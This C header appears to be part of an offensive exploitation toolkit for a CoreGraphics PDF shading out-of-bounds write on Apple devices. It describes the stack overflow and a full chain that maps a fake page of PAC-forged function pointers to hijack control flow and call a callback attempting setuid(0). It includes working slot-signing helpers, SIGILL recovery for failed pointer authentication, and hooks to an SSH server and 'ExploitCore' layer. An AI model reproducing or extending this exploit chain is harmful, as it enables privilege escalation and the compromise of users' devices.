#pragma once
#include <stdint.h>
#include <stdbool.h>
#include <stddef.h>
#include <string.h>

// --- shared fake-page PAC slot signing (fill and verify MUST agree) ---------
//
// sp_fill_fake_page() stores a PAC-signed callback at EVERY 8-byte slot, then
// overwrites the even slots with a second (blended-zero) variant. The page
// verifier must reconstruct exactly those bytes; if it recomputes a different
// variant for any slot it flags our own fill as "changed", which makes
// oob_confirmed a guaranteed false positive. Both sides therefore go through
// these helpers.
//
// On device the real ptrauth intrinsics are used. A host test injects
// deterministic stubs by defining SP_PTRAUTH_BLEND / SP_PTRAUTH_SIGN first.
#ifndef SP_PTRAUTH_BLEND
#include <ptrauth.h>
#define SP_PTRAUTH_BLEND(slot) ptrauth_blend_discriminator((slot), 0)
#endif
#ifndef SP_PTRAUTH_SIGN
#define SP_PTRAUTH_SIGN(cb, disc) \
    ptrauth_sign_unauthenticated((cb), ptrauth_key_function_pointer, (disc))
#endif

// Discriminator for the 8-byte slot at page-relative offset `off`:
// even slots (off & 8 == 0) -> blended-zero variant; odd slots -> address
// diversity. Both the filler and the verifier key off this.
static inline uintptr_t sp_fake_slot_disc(void *slot, size_t off) {
    return (off & 8) == 0 ? (uintptr_t)SP_PTRAUTH_BLEND(slot) : (uintptr_t)slot;
}

static inline void *sp_fake_slot_ptr(void *raw_cb, void *slot, size_t off) {
    return SP_PTRAUTH_SIGN(raw_cb, sp_fake_slot_disc(slot, off));
}

// Count bytes in `page` that differ from the slot signature sp_fill_fake_page()
// would store (0xCC untouched fill bytes are ignored). Returns the count and,
// via *first_out, the offset of the first such byte (-1 if none).
static inline size_t sp_fake_page_changed(const uint8_t *page, size_t size,
                                          void *raw_cb, int *first_out) {
    size_t changed = 0;
    int first = -1;
    for (size_t off = 0; off + 8 <= size; off += 8) {
        uint64_t sig;
        void *s = sp_fake_slot_ptr(raw_cb, (void *)(uintptr_t)(page + off), off);
        memcpy(&sig, &s, sizeof(sig));
        for (int b = 0; b < 8; b++) {
            uint8_t expected = ((uint8_t *)&sig)[b];
            size_t idx = off + (size_t)b;
            if (page[idx] != expected && page[idx] != 0xCC) {
                if (first < 0) first = (int)idx;
                changed++;
            }
        }
    }
    if (first_out) *first_out = first;
    return changed;
}

// CVE-2026-112611: CoreGraphics Type-5 shading / Type-2 function OOB write
// exploitation module.
//
// Bug: _cg_shading_type5_draw builds a 72-byte stack VLA record per triangle
// vertex (color area at record+0x20).  With /Function /Range dimension R != nc,
// CGFunctionEvaluate writes R doubles starting at record+0x20, smashing the
// stack above the VLA when R is large (R=136 → 1088 bytes OOB).
//
// Exploitation chain implemented here:
//   1. OOB write smashes spilled mesh pointer on the CG call stack.
//   2. CG loads the smashed pointer and dereferences [mesh+0x1c] → READ fault.
//   3. Our handler maps a fake page at that address (MAP_FIXED) and fills it
//      with our callback pointer at every 8-byte slot, signed with address
//      diversity via ptrauth_sign_unauthenticated so BLRAA authenticates.
//   4. CPU retries the load → reads our signed pointer → CG calls it.
//   5. sp_privilege_callback() fires: attempts setuid(0)/setgid(0), records uid,
//      sets g_sp_got_exec = 1 for the Swift layer to chain with ExploitCore.
//
// If PAC auth fails (wrong discriminant) we catch SIGILL, skip the failing
// instruction via ucontext PC fixup, and record pac_sigill so the caller
// can try a different discriminant strategy.

typedef struct {
    bool     oob_confirmed;  // at least one byte on the mapped page changed
    bool     fault_caught;   // SIGSEGV/SIGBUS fired (the mesh-ptr read fault)
    bool     got_exec;       // sp_privilege_callback() was called
    bool     pac_sigill;     // SIGILL caught (PAC auth failure on our fake ptr)
    uint32_t uid_after;      // getuid() result inside the callback (0 = success)
    int32_t  bytes_changed;  // non-0xCC bytes in the mapped page
    uint32_t first_offset;   // byte offset of first change within mapped page
    uint64_t fault_page;     // page-aligned base of the mapped fake page
    uint32_t pdf_bytes;      // size of generated PDF
    uint8_t  sample[64];     // first up to 64 changed bytes (from first_offset)
    char     log[512];       // human-readable summary
} shading_112611_result;

shading_112611_result spby_shading_112611(void);

// Exposed for SSHServer.swift to poll after the render call returns.
int  sp_got_exec(void);
int  sp_uid_result(void);
